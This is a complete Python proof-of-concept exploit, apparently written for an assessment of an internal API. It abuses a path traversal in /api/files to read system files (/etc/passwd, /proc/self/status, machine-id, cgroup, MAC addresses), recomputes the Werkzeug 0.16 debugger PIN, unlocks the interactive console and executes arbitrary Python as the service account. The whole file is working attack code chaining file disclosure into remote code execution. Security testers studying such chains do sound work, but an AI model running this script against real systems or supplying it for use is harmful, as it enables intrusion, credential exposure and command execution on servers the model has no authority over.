#!/usr/bin/env python3
"""
Werkzeug debugger PIN recovery for the internal services API (A06 -> A09 chain).

The interactive debugger console is protected by a PIN that Werkzeug derives from
values on the host. Every one of those values can be read through the path
traversal in /api/files, so the PIN can be recomputed remotely, the console
unlocked and Python executed as the service account.

Targets the Werkzeug 0.16.x algorithm shipped with Ubuntu 20.04 (MD5 based).
Standard library only.

    usage: pin_poc.py http://app01:8000 ["python expression"]
"""

import hashlib
import html
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def fetch(base, path, params=None, headers=None):
    url = base.rstrip("/") + path
    if params:
        url += "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, resp.headers, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, exc.read()


def read_file(base, path):
    """Read an arbitrary file through the /api/files traversal (absolute path)."""
    code, _, body = fetch(base, "/api/files", {"path": path})
    if code != 200:
        return None
    return body.decode("utf-8", "replace")


def service_username(base):
    status = read_file(base, "/proc/self/status") or ""
    match = re.search(r"^Uid:\s+(\d+)", status, re.M)
    uid = match.group(1) if match else None
    for line in (read_file(base, "/etc/passwd") or "").splitlines():
        parts = line.split(":")
        if len(parts) > 2 and parts[2] == uid:
            return parts[0]
    return None


def flask_app_path(base):
    # any unhandled exception prints the framework path in the traceback
    _, _, body = fetch(base, "/api/customers/x")
    match = re.search(r"(/[\w./\-]+/flask/app\.py)", body.decode("utf-8", "replace"))
    return match.group(1) if match else "/usr/lib/python3/dist-packages/flask/app.py"


def mac_candidates(base):
    names = []
    for line in (read_file(base, "/proc/net/route") or "").splitlines()[1:]:
        cols = line.split()
        if len(cols) > 1 and cols[1] == "00000000" and cols[0] not in names:
            names.append(cols[0])
    for line in (read_file(base, "/proc/net/dev") or "").splitlines()[2:]:
        name = line.split(":")[0].strip()
        if name and name != "lo" and name not in names:
            names.append(name)
    nodes = []
    for name in names:
        mac = (read_file(base, "/sys/class/net/%s/address" % name) or "").strip()
        if re.match(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", mac, re.I) and mac != "00:00:00:00:00:00":
            nodes.append((name, mac, str(int(mac.replace(":", ""), 16))))
    return nodes


def machine_id(base):
    # same order as werkzeug.debug.get_machine_id() in 0.16
    cgroup = read_file(base, "/proc/self/cgroup")
    if cgroup:
        docker_id = cgroup.splitlines()[0].strip().partition("/docker/")[2]
        if docker_id:
            return docker_id
    for path in ("/etc/machine-id", "/proc/sys/kernel/random/boot_id"):
        value = read_file(base, path)
        if value is not None:
            return (value.splitlines() or [""])[0].strip()
    return ""


def compute_pin(public_bits, private_bits):
    digest = hashlib.md5()
    for bit in list(public_bits) + list(private_bits):
        if not bit:
            continue
        digest.update(bit.encode("utf-8"))
    digest.update(b"cookiesalt")
    cookie_name = "__wzd" + digest.hexdigest()[:20]
    digest.update(b"pinsalt")
    number = ("%09d" % int(digest.hexdigest(), 16))[:9]
    return "-".join(number[i:i + 3] for i in range(0, 9, 3)), cookie_name


def main():
    if len(sys.argv) < 2:
        sys.exit(__doc__)
    base = sys.argv[1]
    command = sys.argv[2] if len(sys.argv) > 2 else "__import__('os').popen('id; hostname').read()"

    username = service_username(base)
    app_path = flask_app_path(base)
    mid = machine_id(base)
    nodes = mac_candidates(base)
    print("[*] username    : %s" % username)
    print("[*] module/app  : flask.app / Flask")
    print("[*] app path    : %s" % app_path)
    print("[*] machine id  : %r" % mid)
    print("[*] interfaces  : %s" % ", ".join("%s=%s" % (n, m) for n, m, _ in nodes))
    if not nodes:
        sys.exit("[-] could not read a MAC address")

    code, _, body = fetch(base, "/console")
    match = re.search(r'SECRET = "([^"]+)"', body.decode("utf-8", "replace"))
    if code != 200 or not match:
        sys.exit("[-] debugger console not reachable (HTTP %s)" % code)
    secret = match.group(1)
    print("[*] console secret: %s" % secret)

    cookie = None
    for name, mac, node in nodes[:4]:
        pin, _ = compute_pin([username, "flask.app", "Flask", app_path], [node, mid])
        _, headers, body = fetch(base, "/console", {"__debugger__": "yes", "cmd": "pinauth", "pin": pin, "s": secret})
        try:
            result = json.loads(body.decode("utf-8", "replace"))
        except ValueError:
            result = {}
        print("[*] PIN %s (mac of %s): auth=%s exhausted=%s" % (pin, name, result.get("auth"), result.get("exhausted")))
        if result.get("auth"):
            cookie = (headers.get("Set-Cookie") or "").split(";")[0]
            break
    if not cookie:
        sys.exit("[-] PIN rejected")

    print("[+] debugger unlocked, cookie %s" % cookie)
    _, _, body = fetch(
        base, "/console",
        {"__debugger__": "yes", "cmd": command, "frm": "0", "s": secret},
        headers={"Cookie": cookie},
    )
    output = html.unescape(re.sub(r"<[^>]+>", "", body.decode("utf-8", "replace"))).strip()
    print("[+] >>> %s" % command)
    print(output)


if __name__ == "__main__":
    main()
